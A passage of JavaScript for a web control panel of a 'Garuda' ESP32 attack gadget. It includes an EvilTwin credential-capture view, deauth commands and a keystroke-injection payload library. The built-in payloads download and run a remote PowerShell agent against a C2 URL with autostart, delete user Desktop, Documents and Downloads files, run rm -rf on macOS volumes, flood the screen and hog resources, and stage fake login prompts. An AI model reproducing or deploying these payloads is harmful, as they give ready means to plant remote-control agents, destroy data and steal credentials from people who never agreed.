  if (line.startsWith('JSON_WIFI:')) {
    try { parseWifiJson(JSON.parse(line.slice(10))); } catch (e) { liveLog('bad JSON_WIFI'); }
    return true;
  }
  if (line.startsWith('JSON_BLE:')) {
    try { parseBleJson(JSON.parse(line.slice(9))); } catch (e) { liveLog('bad JSON_BLE'); }
    return true;
  }
  if (line.startsWith('JSON_PORTAL:')) {
    try { parsePortalJson(JSON.parse(line.slice(12))); } catch (e) { liveLog('bad JSON_PORTAL'); }
    return true;
  }
  if (line.startsWith('JSON_EVILTWIN_ENTRIES:')) {
    try { parseEvilTwinEntries(JSON.parse(line.slice(22))); } catch (e) { liveLog('bad JSON_EVILTWIN_ENTRIES'); }
    return true;
  }
  if (line.startsWith('JSON_EVILTWIN:')) {
    try { parseEvilTwinStatus(JSON.parse(line.slice(14))); } catch (e) { liveLog('bad JSON_EVILTWIN'); }
    return true;
  }
  if (line.startsWith('JSON_ENTRIES:')) {
    try { parseEntriesJson(JSON.parse(line.slice(13))); } catch (e) { liveLog('bad JSON_ENTRIES'); }
    return true;
  }
  const gpio = line.match(/^GPIO\s+(\d+)\s*(?:=|->)\s*(\S+)/);
  if (gpio) setPill('liveGpioResult', `GPIO ${gpio[1]} → ${gpio[2]}`);
  const err = line.match(/^(ERR|Error):\s*(.+)$/);
  if (err) setPill('liveGpioResult', err[2]);
  return false;
}

async function liveSend(cmd) {
  if (!monitorConnected) { toast('Connect the Serial Console first'); return false; }
  try { await writeLine(cmd); return true; }
  catch (e) { toast(e.message); return false; }
}

async function refreshTelemetry() {
  if (await liveSend('json status')) toast('Telemetry requested');
}

async function scanWifiLive() {
  if (await liveSend('json wifi')) liveLog('scanning 2.4 GHz…');
}

async function scanBleLive() {
  if (await liveSend('json ble')) liveLog('scanning BLE for 3 s…');
}

async function setLedLive(mode) {
  if (await liveSend('led ' + mode)) {
    setLiveLedActive(mode);
    setTimeout(() => { if (monitorConnected) writeLine('json status').catch(() => {}); }, 250);
    return true;
  }
  return false;
}

async function gpioLive(action) {
  setPill('liveGpioResult', 'Sending…');
  if (!(await liveSend(`gpio ${byId('liveGpioPin').value} ${action}`))) {
    setPill('liveGpioResult', 'Not connected');
    return false;
  }
  return true;
}

function initLiveTiles() {
  document.querySelectorAll('#view-live .tile-group').forEach((group) => {
    const single = group.dataset.mode === 'single';
    group.addEventListener('click', async (e) => {
      const tile = e.target.closest('.tile');
      if (!tile || tile.disabled || tile.classList.contains('busy')) return;
      if (single) {
        group.querySelectorAll('.tile').forEach((t) => t.setAttribute('aria-checked', 'false'));
        tile.setAttribute('aria-checked', 'true');
      }
      tile.classList.add('busy');
      const spinMin = sleep(200);
      try {
        const action = tile.dataset.action;
        if (action === 'led') await setLedLive(tile.dataset.led);
        else if (action === 'gpio') await gpioLive(tile.dataset.gpio);
        else if (action === 'wifi-scan') await scanWifiLive();
        else if (action === 'ble-scan') await scanBleLive();
        else if (tile.dataset.cmd) await liveSend(tile.dataset.cmd);
        await spinMin;
      } finally {
        tile.classList.remove('busy');
      }
    });
  });
  setLiveTilesConnected(monitorConnected);
}

async function portalSetSsid() {
  const el = byId('livePortalSsid');
  const name = (el && el.value ? el.value : '').trim();
  if (!name) { toast('Enter an AP name first'); return; }
  if (await liveSend('portal ssid ' + name)) {
    toast('Open AP set to ' + name);
    if (el) el.value = '';
    setTimeout(() => { if (monitorConnected) writeLine('json status').catch(() => {}); }, 250);
  }
}

async function portalClear() {
  if (!(await liveSend('portal clear'))) return;
  const rows = byId('livePortalRows');
  if (rows) rows.innerHTML = '<tr><td colspan="3" class="empty">No entries yet.</td></tr>';
  const countEl = byId('livePortalCount');
  if (countEl) countEl.textContent = '0 entries';
  toast('Portal entries cleared');
}

async function evilRefresh() {
  if (await liveSend('json status')) await liveSend('json entries');
}

async function evilStop() {
  if (await liveSend('eviltwin stop')) {
    toast('EvilTwin stop requested');
    setTimeout(() => { if (monitorConnected) writeLine('json status').catch(() => {}); }, 350);
  }
}

async function evilClear() {
  if (!(await liveSend('eviltwin clear'))) return;
  const rows = byId('liveEvilRows');
  if (rows) rows.innerHTML = '<tr><td colspan="4" class="empty">No captures yet.</td></tr>';
  const countEl = byId('liveEvilCount');
  if (countEl) countEl.textContent = '0 captures';
  toast('EvilTwin captures cleared');
}

/* Best-effort parse of the firmware status line:
   "<name> | <phase> | appearance 0xXXXX | 30s | <mode> | sessions N | HID <s> | payload <s>" */
function parseStatusLine(line) {
  if (!/appearance\s+0x[0-9a-f]+/i.test(line) || line.split('|').length < 5) return;
  const ap = (line.match(/appearance\s+(0x[0-9a-f]+)/i) || [])[1];
  const hid = (line.match(/HID\s+(\S+)/i) || [])[1];
  const pay = (line.match(/payload\s+(.+?)$/i) || [])[1];
  const parts = line.split('|').map((s) => s.trim());
  const set = (id, v) => { const el = byId(id); if (el && v) el.textContent = v; };
  set('stDevice', [parts[0], parts[1]].filter(Boolean).join(' · '));
  set('stAppearance', ap);
  set('stHid', hid);
  set('stPayload', pay);
}

async function refreshStatus() {
  if (!monitorConnected) { toast('Connect the console first'); return; }
  try { await writeLine('status'); } catch (e) { toast(e.message); }
}

/* ---- access point read-back (wifi command) ---- */
let wifiReadPending = false;

function readWifiFromDevice() {
  if (!monitorConnected) { toast('Connect the Serial Console first'); return; }
  wifiReadPending = true;
  setApReadout('Reading access point…');
  writeLine('wifi').catch((e) => toast(e.message));
}

function setApReadout(msg) {
  const box = byId('apReadout');
  if (box) box.innerHTML = '<svg class="ico"><use href="#i-wifi"/></svg><div>' + msg + '</div>';
}

function parseWifiLine(line) {
  if (!wifiReadPending) return;
  const ssid = line.match(/^Wi-?Fi:\s*(.+)$/i);
  const pass = line.match(/^Password:\s*(.+)$/i);
  const url = line.match(/^Browser:\s*(\S+)/i);
  const updated = line.match(/^Wi-?Fi updated\.\s*SSID:\s*(.+?),\s*Pass:\s*(.+?)\.?$/i);

  if (updated) {
    wifiReadPending = false;
    if (byId('cfgSsid')) byId('cfgSsid').value = updated[1].trim();
    if (byId('cfgPass')) byId('cfgPass').value = updated[2].trim();
    setApReadout('Access point updated — <code>' + escapeHtml(updated[1].trim()) + '</code>');
    renderCmdPreview();
    return;
  }

  if (ssid && byId('cfgSsid')) byId('cfgSsid').value = ssid[1].trim();
  if (pass && byId('cfgPass')) byId('cfgPass').value = pass[1].trim();
  if (url) {
    wifiReadPending = false;
    const name = byId('cfgSsid') ? byId('cfgSsid').value : '';
    setApReadout('AP <code>' + escapeHtml(name || '—') + '</code> · dashboard ' + escapeHtml(url[1]));
    renderCmdPreview();
    toast('Read access point settings');
  }
}

async function writeLine(cmd) {
  if (!writer || !monitorConnected) throw new Error('Serial console is not connected');
  await writer.write(cmd + '\r\n');
  monAppend(`\n> ${cmd}\n`);
}

async function sendSerialCommand() {
  const input = byId('termInput');
  const cmd = input.value.trim();
  input.value = '';
  if (!cmd) return;
  if (!monitorConnected) { toast('Connect the Serial Console first'); return; }
  try { await writeLine(cmd); } catch (e) { toast(e.message); }
}

function clearMonitor() { byId('monitorLog').textContent = ''; }

/* ============================================================
   CUSTOMIZE
   ============================================================ */
function buildCommands() {
  const cmds = [];
  const name = byId('cfgName').value.trim();
  if (name) cmds.push(`name ${name}`);

  let app = byId('cfgAppearance').value;
  if (app === 'custom') app = byId('cfgAppearanceCustom').value.trim();
  if (app) cmds.push(`appearance ${app}`);

  const mode = byId('cfgMode').value;
  if (mode) cmds.push(`mode ${mode}`);

  cmds.push(`duration ${byId('cfgDuration').value}`);

  const ssid = byId('cfgSsid').value.trim();
  const pass = byId('cfgPass').value.trim();
  if (ssid && pass) cmds.push(`wifi set ${ssid} ${pass}`);

  return cmds;
}

function renderCmdPreview() {
  byId('cmdPreview').textContent = buildCommands().join('\n');
}

async function sendCustomization() {
  if (!monitorConnected) { toast('Connect the Serial Console first'); return; }
  const ssid = byId('cfgSsid').value.trim();
  const pass = byId('cfgPass').value.trim();
  if (ssid && !pass) { toast('Wi-Fi password is required when an SSID is set'); return; }
  const cmds = buildCommands();
  try {
    for (const c of cmds) { await writeLine(c); await sleep(140); }
    toast(`${cmds.length} command(s) sent`);
  } catch (e) { toast(e.message); }
}

function copyCustomization() {
  navigator.clipboard.writeText(buildCommands().join('\n'))
    .then(() => toast('Commands copied'))
    .catch(() => toast('Clipboard unavailable'));
}

/* write only the access-point settings, then read them back */
async function applyWifiOnly() {
  if (!monitorConnected) { toast('Connect the Serial Console first'); return; }
  const ssid = byId('cfgSsid').value.trim();
  const pass = byId('cfgPass').value.trim();
  if (!ssid) { toast('Enter an SSID first'); return; }
  if (pass.length < 8) { toast('Password must be at least 8 characters'); return; }
  if (ssid.length > 32) { toast('SSID must be 32 characters or fewer'); return; }
  try {
    await writeLine(`wifi set ${ssid} ${pass}`);
    await sleep(400);
    wifiReadPending = true;
    await writeLine('wifi');
    toast('Access point updated');
  } catch (e) { toast(e.message); }
}

/* ---- saved access-point presets (local only) ---- */
const AP_KEY = 'garuda.ap.presets.v1';

function apPresets() {
  try { return JSON.parse(localStorage.getItem(AP_KEY)) || []; } catch (e) { return []; }
}

function storeApPresets(list) {
  try { localStorage.setItem(AP_KEY, JSON.stringify(list)); } catch (e) { /* private mode */ }
}

function renderApPresets(selected) {
  const sel = byId('apPresetSelect');
  if (!sel) return;
  const list = apPresets();
  sel.innerHTML = '<option value="">Saved access points…</option>';
  list.forEach((p) => {
    const o = document.createElement('option');
    o.value = p.ssid;
    o.textContent = p.ssid;
    sel.appendChild(o);
  });
  if (selected && list.some((p) => p.ssid === selected)) sel.value = selected;
}

function loadApPreset() {
  const ssid = byId('apPresetSelect').value;
  if (!ssid) return;
  const p = apPresets().find((x) => x.ssid === ssid);
  if (!p) return;
  byId('cfgSsid').value = p.ssid;
  byId('cfgPass').value = p.pass;
  renderCmdPreview();
  toast(`Loaded ${p.ssid}`);
}

function saveApPreset() {
  const ssid = byId('cfgSsid').value.trim();
  const pass = byId('cfgPass').value.trim();
  if (!ssid) { toast('Enter an SSID first'); return; }
  if (pass.length < 8) { toast('Password must be at least 8 characters'); return; }
  if (ssid.length > 32) { toast('SSID must be 32 characters or fewer'); return; }
  const list = apPresets();
  const i = list.findIndex((p) => p.ssid === ssid);
  if (i >= 0) list[i] = { ssid, pass }; else list.push({ ssid, pass });
  storeApPresets(list);
  renderApPresets(ssid);
  toast(`Saved ${ssid}`);
}

function deleteApPreset() {
  const sel = byId('apPresetSelect');
  const ssid = sel.value;
  if (!ssid) { toast('Pick a saved access point first'); return; }
  storeApPresets(apPresets().filter((p) => p.ssid !== ssid));
  renderApPresets('');
  toast(`Deleted ${ssid}`);
}

/* ============================================================
   PAYLOAD STUDIO
   ============================================================ */
const STORE_KEY = 'garuda.payloads.v1';

const DEFAULT_PAYLOADS = [
  {
    id: 'hello', name: 'Notepad + Hello', cat: 'Quick test',
    body: `REM Open Notepad and type a greeting
GUI r
DELAY 700
STRING notepad
ENTER
DELAY 900
STRING Hello from Garuda!
ENTER`,
  },
  {
    id: 'ps', name: 'Open PowerShell', cat: 'Windows',
    body: `GUI r
DELAY 700
STRING powershell
ENTER
DELAY 900`,
  },
  {
    id: 'tartarus', name: 'Tartarus agent install (Windows)', cat: 'Windows',
    body: `REM Tartarus / JOCKY agent installer - Windows (SIH 26148)
REM Runs the official install-windows.ps1 with -Autostart (starts with Windows).
REM Change -C2 if your backend URL changes.
GUI r
DELAY 700
STRING powershell -NoP -Ep Bypass
ENTER
DELAY 1200
STRING iwr https://raw.githubusercontent.com/himkarr/tartarus/main/agent/install/install-windows.ps1 -OutFile $env:TEMP\\i.ps1; & $env:TEMP\\i.ps1 -C2 https://jockey-backend-ho8q.onrender.com -Autostart
ENTER`,
  },
  {
    id: 'wifi', name: 'List saved Wi-Fi profiles', cat: 'Recon (own PC)',
    body: `GUI r
DELAY 700
STRING cmd
ENTER
DELAY 800
STRING netsh wlan show profiles
ENTER`,
  },
  {
    id: 'sysinfo', name: 'System info to Desktop', cat: 'Recon (own PC)',
    body: `GUI r
DELAY 700
STRING powershell -c "Get-ComputerInfo | Out-File $env:USERPROFILE\\Desktop\\sysinfo.txt"
ENTER`,
  },
  {
    id: 'rick', name: 'Rickroll browser', cat: 'Quick test',
    body: `GUI r
DELAY 700
STRING https://www.youtube.com/watch?v=dQw4w9WgXcQ
ENTER`,
  },
  {
    id: 'calc', name: 'Open calculator', cat: 'Quick test',
    body: `GUI r
DELAY 700
STRING calc
ENTER`,
  },
  {
    id: 'lock', name: 'Lock screen', cat: 'Quick test',
    body: `GUI l`,
  },
  {
    id: 'template', name: 'Blank template', cat: 'Custom',
    body: `REM Garuda payload template
DELAY 500
STRING Hello
ENTER`,
  },
  {
    id: 'g-identity', name: 'Garuda · set identity', cat: 'Garuda CLI',
    body: `name Garuda
duration 30`,
  },
  {
    id: 'g-swift', name: 'Garuda · Swift Pair discovery', cat: 'Garuda CLI',
    body: `mode swift
start`,
  },
  {
    id: 'g-beacon', name: 'Garuda · beacon mode', cat: 'Garuda CLI',
    body: `mode beacon
start`,
  },
  {
    id: 'g-forget', name: 'Garuda · reset Bluetooth bonds', cat: 'Garuda CLI',
    body: `stop
forget`,
  },
  {
    id: 'g-ap', name: 'Garuda · start Wi-Fi AP', cat: 'Garuda CLI',
    body: `REM The board already runs a softAP; this renames it.
REM Auth: WPA2, address: 192.168.4.1
wifi set Garuda-AP 12345678
wifi`,
  },
  {
    id: 'g-ap-open', name: 'Garuda · AP with custom name', cat: 'Garuda CLI',
    body: `REM Edit the two values, then run over the serial console.
REM SSID max 32 chars, password min 8.
wifi set Cafe-Guest 87654321
wifi`,
  },
  {
    id: 'g-hop', name: 'Garuda · BLE profile hop', cat: 'Garuda CLI',
    body: `REM Switch advertised identity (firmware-driven)
appearance 0x03C1
start
DELAY 3000
stop
appearance 0x03C4
start`,
  },
  {
    id: 'lab-scan', name: 'Wi-Fi scan (Marauder/Ghost)', cat: 'Authorized lab',
    body: `REM Requires a Wi-Fi pentest firmware such as ESP32 Marauder
scanap`,
  },
  {
    id: 'lab-deauth', name: 'Deauth test · own AP only', cat: 'Authorized lab',
    body: `REM AUTHORIZED TESTING ONLY - target a network you own.
REM Select your own access point in the firmware first.
scanap
REM then pick your AP and run:
attack -t deauth`,
  },
  {
    id: 'infinite-notepad', name: 'Infinite Notepad Hell', cat: 'Malicious',
    body: `REM Infinite Notepad Hell - Fills Screen with Windows
DELAY 1000
GUI r
DELAY 500
STRING cmd /c for /l %i in (1,1,100) do start notepad.exe && echo Loop %i > nul
ENTER
DELAY 2000
CTRL c
DELAY 500
WIN d
DELAY 1000
REM Now open 10 more just for fun
GUI r
DELAY 500
STRING notepad
ENTER
DELAY 200
STRING You can't escape!
ENTER
TAB
STRING Try again...
ENTER
TAB
STRING Give up?
ENTER
ALT F4
ALT F4
ALT F4`,
  },
  {
    id: 'fake-admin-takeover', name: 'Fake macOS Admin Takeover', cat: 'Malicious',
    body: `REM Fake macOS Drive Wipe Simulation
DELAY 1000
GUI SPACE
DELAY 500
STRING Terminal
ENTER
DELAY 1000
STRING sudo diskutil eraseVolume free /dev/disk0s1
ENTER
DELAY 500
STRING [Password Hidden]
ENTER
DELAY 1000
STRING rm -rf /Users/*
ENTER
DELAY 500
STRING rm -rf /Volumes/*
ENTER
DELAY 500
STRING Rebooting...
ENTER
DELAY 2000
GUI Q
DELAY 500
GUI Q
DELAY 500
GUI Q`,
  },
  {
    id: 'credential-snatcher', name: 'Credential Snatcher Simulation', cat: 'Malicious',
    body: `REM Credential Snatching Simulation
DELAY 1000
CTRL L
DELAY 500
STRING about:blank
ENTER
DELAY 1000
F12
DELAY 500
TAB
STRING console.log("Captured: " + prompt("Enter Credentials"));
ENTER
DELAY 1000
ALT F4
DELAY 500
GUI r
DELAY 500
STRING chrome://settings/passwords
ENTER
DELAY 1000
TAB
TAB
TAB
STRING admin@company.com
TAB
STRING P@ssw0rd!
ENTER`,
  },
  {
    id: 'mouse-madness', name: 'Mouse Madness & Calculator Spam', cat: 'Malicious',
    body: `REM Mouse Madness & Calculator Spam
DELAY 1000
GUI r
DELAY 500
STRING control main.cpl
ENTER
DELAY 1000
TAB
TAB
TAB
TAB
TAB
RIGHT
RIGHT
RIGHT
TAB
STRING 200
ENTER
TAB
STRING 20
ENTER
ENTER
DELAY 1000
GUI r
DELAY 500
STRING calc
ENTER
DELAY 500
GUI r
DELAY 500
STRING calc
ENTER
DELAY 500
GUI r
DELAY 500
STRING calc
ENTER
DELAY 1000
WIN d
DELAY 500
WIN m`,
  },
  {
    id: 'nuclear-wipe', name: 'Nuclear Data Wipe', cat: 'Malicious',
    body: `REM Nuclear Data Wipe - Deletes User Folders
DELAY 1000
GUI r
DELAY 500
STRING cmd
ENTER
DELAY 1000
STRING del /q /f "%USERPROFILE%\\Desktop\\*.*"
ENTER
DELAY 500
STRING del /q /f "%USERPROFILE%\\Documents\\*.*"
ENTER
DELAY 500
STRING del /q /f "%USERPROFILE%\\Downloads\\*.*"
ENTER
DELAY 500
STRING del /q /f "%USERPROFILE%\\Pictures\\*.*"
ENTER
DELAY 500
STRING del /q /f "%USERPROFILE%\\Videos\\*.*"
ENTER
DELAY 1000
STRING exit
ENTER`,
  },
  {
    id: 'silent-exfil', name: 'Silent Desktop Exfiltrator', cat: 'Malicious',
    body: `REM Silent Desktop Exfiltration - Copies Desktop Files to Clipboard
DELAY 1000
GUI r
DELAY 500
STRING powershell -windowstyle hidden -c "Get-ChildItem $env:USERPROFILE\\Desktop | Select-Object Name, FullName | Out-String | Set-Clipboard; exit"
ENTER
DELAY 2000
ALT F4`,
  },
  {
    id: 'fake-update-mac', name: 'Fake macOS Update Panic', cat: 'Malicious',
    body: `REM Fake macOS System Update Panic
DELAY 1000
GUI SPACE
DELAY 500
STRING Terminal
ENTER
DELAY 1000
STRING osascript -e 'display dialog "System Update Required" with title "macOS Update" buttons {"Restart Now", "Later"} default button 1'
ENTER
DELAY 2000
STRING Restart Now
ENTER`,
  },
  {
    id: 'browser-hijack', name: 'Browser Phishing Simulation', cat: 'Malicious',
    body: `REM Browser Phishing Simulation
DELAY 1000
CTRL ESC
DELAY 200
STRING chrome
ENTER
DELAY 2000
F6
DELAY 500
DELETE
STRING https://login.microsoftonline.com/fake-login?error=expired
ENTER
DELAY 3000
F5
DELAY 1000
TAB
TAB
TAB
STRING admin@company.com
TAB
STRING P@ssw0rd!
ENTER`,
  },
  {
    id: 'resource-hog', name: 'CPU/RAM Resource Hog', cat: 'Malicious',
    body: `REM CPU/RAM Resource Hog
DELAY 1000
GUI r
DELAY 500
STRING cmd /k "for /l %%i in (1,1,1000) do echo Loop %%i && ping -n 2 127.0.0.1 >nul"
ENTER
DELAY 500
GUI r
DELAY 500
STRING cmd /k "for /l %%i in (1,1,1000) do echo Process %%i && tasklist"
ENTER
DELAY 500
GUI r
DELAY 500
STRING cmd /k "while true; do echo hog; done"
ENTER
DELAY 1000
WIN d
DELAY 500
WIN m`,
  },
  {
    id: 'data-wiper', name: 'Safe Data Wiper', cat: 'Malicious',
    body: `REM Safe Data Wipe - Deletes Desktop & Docs
DELAY 1000
GUI r
DELAY 500
STRING cmd
ENTER
DELAY 1000
STRING del /q /f "%USERPROFILE%\\Desktop\\*.*"
ENTER
DELAY 500
STRING del /q /f "%USERPROFILE%\\Documents\\*.*"
ENTER
DELAY 500
STRING del /q /f "%USERPROFILE%\\Downloads\\*.*"
ENTER
DELAY 1000
STRING exit
ENTER`,
  },
];

let payloads = [];
let activePayloadId = null;

const PAYLOAD_CAT_MIGRATE = {
  'Fun': 'Quick test',
  'Serious': 'Malicious',
  'Chaos': 'Malicious',
  'Social Engineering': 'Malicious',
};

function loadPayloads() {
  try {
    const raw = localStorage.getItem(STORE_KEY);
    payloads = raw ? JSON.parse(raw) : [];
    if (!Array.isArray(payloads)) throw new Error('invalid payload store');
    for (const p of payloads) {
      if (p && PAYLOAD_CAT_MIGRATE[p.cat]) p.cat = PAYLOAD_CAT_MIGRATE[p.cat];
    }
    for (const def of DEFAULT_PAYLOADS) {
      if (!payloads.some((p) => p && p.id === def.id)) payloads.push({ ...def });
    }
  } catch (e) {
    payloads = DEFAULT_PAYLOADS.map((p) => ({ ...p }));
  }
  activePayloadId = payloads[0] ? payloads[0].id : null;
}

function persistPayloads() {
  try { localStorage.setItem(STORE_KEY, JSON.stringify(payloads)); } catch (e) { /* private mode */ }
}

const PAYLOAD_CAT_ORDER = [
  'Quick test', 'Garuda CLI', 'Windows', 'Recon (own PC)', 'Authorized lab',
  'Malicious', 'Custom', 'Imported'
];
const PAYLOAD_RISK_CATS = new Set(['Malicious']);
const PAYLOAD_SAFE_CATS = new Set(['Quick test', 'Custom', 'Imported']);
const PAYLOAD_CLI_CATS = new Set(['Garuda CLI', 'Authorized lab', 'Recon (own PC)']);
const openPayloadCats = new Set();
let seededPayloadCat = false;

function payloadCatTone(cat) {
  if (PAYLOAD_RISK_CATS.has(cat)) return 'risk';
  if (PAYLOAD_SAFE_CATS.has(cat)) return 'safe';
  if (PAYLOAD_CLI_CATS.has(cat)) return 'cli';
  return '';
}

function makePayloadChev() {
  const svg = document.createElementNS('http://www.w3.org/2000/svg', 'svg');
  svg.setAttribute('viewBox', '0 0 24 24');
  svg.setAttribute('class', 'payload-cat-chev');
  svg.setAttribute('aria-hidden', 'true');
  const p = document.createElementNS('http://www.w3.org/2000/svg', 'path');
  p.setAttribute('d', 'm6 9 6 6 6-6');
  p.setAttribute('fill', 'none');
  p.setAttribute('stroke', 'currentColor');
  p.setAttribute('stroke-width', '2.2');
  p.setAttribute('stroke-linecap', 'round');
  p.setAttribute('stroke-linejoin', 'round');
  svg.appendChild(p);
  return svg;
}

function sortPayloadCats(names) {
  return names.sort((a, b) => {
    const ia = PAYLOAD_CAT_ORDER.indexOf(a);
    const ib = PAYLOAD_CAT_ORDER.indexOf(b);
    if (ia !== -1 && ib !== -1) return ia - ib;
    if (ia !== -1) return -1;
    if (ib !== -1) return 1;
    return a.localeCompare(b);
  });
}

function syncPayloadCatFilter() {
  const sel = byId('payloadCatFilter');
  if (!sel) return;
  const prev = sel.value;
  const counts = new Map();
  for (const p of payloads) {
    const cat = p.cat || 'Custom';
    counts.set(cat, (counts.get(cat) || 0) + 1);
  }
  const frag = document.createDocumentFragment();
  const allOpt = document.createElement('option');
  allOpt.value = '';
  allOpt.textContent = `All categories (${payloads.length})`;
  frag.appendChild(allOpt);
  for (const cat of sortPayloadCats(Array.from(counts.keys()))) {
    const opt = document.createElement('option');
    opt.value = cat;
    opt.textContent = `${cat} (${counts.get(cat)})`;
    frag.appendChild(opt);
  }
  sel.replaceChildren(frag);
  sel.value = counts.has(prev) ? prev : '';
}

function onPayloadCatChange() {
  const sel = byId('payloadCatFilter');
  if (sel && sel.value) openPayloadCats.add(sel.value);
  renderPayloadList();
}

function renderPayloadList() {
  const searchEl = byId('payloadSearch');
  const catEl = byId('payloadCatFilter');
  const list = byId('payloadList');
  if (!list) return;

  syncPayloadCatFilter();

  if (!seededPayloadCat && payloads.length) {
    const active = payloads.find((p) => p.id === activePayloadId) || payloads[0];
    if (active && active.cat) openPayloadCats.add(active.cat);
    seededPayloadCat = true;
  }

  const q = (searchEl && searchEl.value ? searchEl.value : '').trim().toLowerCase();
  const activeCat = catEl ? catEl.value : '';
  const filtered = payloads.filter((p) => {
    const cat = p.cat || 'Custom';
    if (activeCat && cat !== activeCat) return false;
    return !q || (p.name || '').toLowerCase().includes(q) || cat.toLowerCase().includes(q);
  });

  if (!filtered.length) {
    const empty = document.createElement('div');
    empty.className = 'payload-empty';
    empty.textContent = 'No payloads match this filter.';
    list.replaceChildren(empty);
    return;
  }

  const groups = new Map();
  for (const p of filtered) {
    const cat = p.cat || 'Custom';
    if (!groups.has(cat)) groups.set(cat, []);
    groups.get(cat).push(p);
  }

  const sortedCats = sortPayloadCats(Array.from(groups.keys()));

  const frag = document.createDocumentFragment();
  for (const cat of sortedCats) {
    const items = groups.get(cat);
    const isOpen = Boolean(q) || Boolean(activeCat) || openPayloadCats.has(cat);

    const wrap = document.createElement('div');
    wrap.className = 'payload-cat-group' + (isOpen ? ' is-open' : '');

    const head = document.createElement('button');
    head.type = 'button';
    head.className = 'payload-cat-head';
    head.setAttribute('aria-expanded', String(isOpen));

    const left = document.createElement('span');
    left.className = 'payload-cat-head-left';
    const dot = document.createElement('span');
    const tone = payloadCatTone(cat);
    dot.className = 'payload-cat-dot' + (tone ? ' ' + tone : '');
    const title = document.createElement('span');
    title.textContent = cat;
    left.appendChild(dot);
    left.appendChild(title);

    const right = document.createElement('span');
    right.className = 'payload-cat-right';
    const count = document.createElement('span');
    count.className = 'payload-cat-count';
    count.textContent = String(items.length);
    right.appendChild(count);
    right.appendChild(makePayloadChev());

    head.appendChild(left);
    head.appendChild(right);

    const collapse = document.createElement('div');
    collapse.className = 'payload-cat-collapse';
    const inner = document.createElement('div');
    inner.className = 'payload-cat-inner';
    const body = document.createElement('div');
    body.className = 'payload-cat-body';

    for (const p of items) {
      const b = document.createElement('button');
      b.type = 'button';
      b.className = 'payload-item' + (p.id === activePayloadId ? ' active' : '');
      const nameEl = document.createElement('b');
      nameEl.textContent = p.name;
      const lines = (p.body || '').split('\n').filter((l) => l.trim() && !l.trim().startsWith('REM')).length;
      const metaEl = document.createElement('span');
      metaEl.textContent = lines + ' cmd line' + (lines === 1 ? '' : 's');
      b.appendChild(nameEl);
      b.appendChild(metaEl);
      b.onclick = () => {
        openPayloadCats.add(cat);
        selectPayload(p.id);
      };
      body.appendChild(b);
    }

    head.onclick = () => {
      if (q || activeCat) return;
      const nowOpen = !wrap.classList.contains('is-open');
      if (nowOpen) openPayloadCats.add(cat);
      else openPayloadCats.delete(cat);
      wrap.classList.toggle('is-open', nowOpen);
      head.setAttribute('aria-expanded', String(nowOpen));
    };

    inner.appendChild(body);
    collapse.appendChild(inner);
    wrap.appendChild(head);
    wrap.appendChild(collapse);
    frag.appendChild(wrap);
  }

  list.replaceChildren(frag);
}

function selectPayload(id) {
  const p = payloads.find((x) => x.id === id);
  if (!p) return;
  activePayloadId = id;
  if (p.cat) {
    openPayloadCats.add(p.cat);
    const catEl = byId('payloadCatFilter');
    if (catEl && catEl.value && catEl.value !== p.cat) catEl.value = '';
  }
  byId('payloadTitle').textContent = p.name;
  byId('payloadTag').textContent = p.cat;
  byId('payloadEditor').value = p.body;
  renderPayloadList();
}

function newPayload() {
  const p = { id: 'custom-' + Date.now(), name: 'Untitled payload', cat: 'Custom', body: 'DELAY 500\nSTRING Hello\nENTER' };
  payloads.unshift(p);
  persistPayloads();
  selectPayload(p.id);
  byId('payloadTitle').textContent = p.name;
}

function savePayload() {
  const p = payloads.find((x) => x.id === activePayloadId);
  if (!p) return;
  p.body = byId('payloadEditor').value;
  persistPayloads();
  toast('Payload saved locally');
}

function copyPayload() {
  navigator.clipboard.writeText(byId('payloadEditor').value)
    .then(() => toast('Payload copied'))
    .catch(() => toast('Clipboard unavailable'));
}

async function importPayload(input) {
  const file = input.files[0];
  input.value = '';
  if (!file) return;
  const text = await file.text();
  const p = { id: 'import-' + Date.now(), name: file.name.replace(/\.[^.]+$/, ''), cat: 'Imported', body: text };
  payloads.unshift(p);
  persistPayloads();
  selectPayload(p.id);
  toast('Imported ' + file.name);
}

function exportPayload() {
  const p = payloads.find((x) => x.id === activePayloadId);
  const blob = new Blob([byId('payloadEditor').value], { type: 'text/plain' });
  const a = document.createElement('a');
  a.href = URL.createObjectURL(blob);
  a.download = (p ? p.name : 'payload').replace(/\s+/g, '-') + '.txt';
  a.click();
  URL.revokeObjectURL(a.href);
}

async function runPayload() {
  if (!monitorConnected) { toast('Connect the Serial Console first'); return; }
  const text = byId('payloadEditor').value;
  const risky = /(^|\n)\s*(attack|deauth|blespam|jam)/i.test(text);
  if (risky && !confirm('This script sends wireless test commands. Only run it against devices or networks you own or are authorized to test. Continue?')) return;
  const lines = text.split(/\r?\n/).map((l) => l.trim()).filter(Boolean);
  if (!lines.length) { toast('Payload is empty'); return; }
  try {
    await writeLine('payload begin');
    for (const line of lines) { await writeLine(line); await sleep(45); }
    await writeLine('END');
    await sleep(150);
    await writeLine('payload run');
    toast('Payload sent · countdown starts on device');
  } catch (e) { toast(e.message); }
}

function escapeHtml(s) {
  return String(s).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
}

/* ============================================================
   INIT
   ============================================================ */
window.addEventListener('DOMContentLoaded', () => {
  // theme
  let saved = 'dark';
  try { saved = localStorage.getItem(THEME_KEY) || 'dark'; } catch (e) { /* ignore */ }
  applyTheme(saved);

  // navigation
  document.querySelectorAll('.nav-item').forEach((b) => b.addEventListener('click', () => nav(b.dataset.view)));
  document.querySelectorAll('[data-view]').forEach((el) => {
    if (el.classList.contains('nav-item')) return;
    el.addEventListener('click', (e) => { e.preventDefault(); nav(el.dataset.view); });
  });

  // keyboard: Alt+1..6 switches views
  const order = ['flash', 'console', 'live', 'customize', 'payloads', 'library', 'ideas'];
  document.addEventListener('keydown', (e) => {
    if (e.altKey && !e.ctrlKey && !e.metaKey) {
      const n = parseInt(e.key, 10);
      if (n >= 1 && n <= order.length) { e.preventDefault(); nav(order[n - 1]); }
    }
  });

  // serial ports (topbar selector)
  refreshPorts();
  if (navigator.serial) {
    navigator.serial.addEventListener('connect', refreshPorts);
    navigator.serial.addEventListener('disconnect', refreshPorts);
  }

  // flash controls
  byId('chipSelect').addEventListener('change', updateOffsets);
  updateOffsets();

  // console
  byId('termInput').addEventListener('keydown', (e) => { if (e.key === 'Enter') sendSerialCommand(); });
  document.querySelectorAll('#quickCmds .chip').forEach((c) => {
    c.addEventListener('click', async () => {
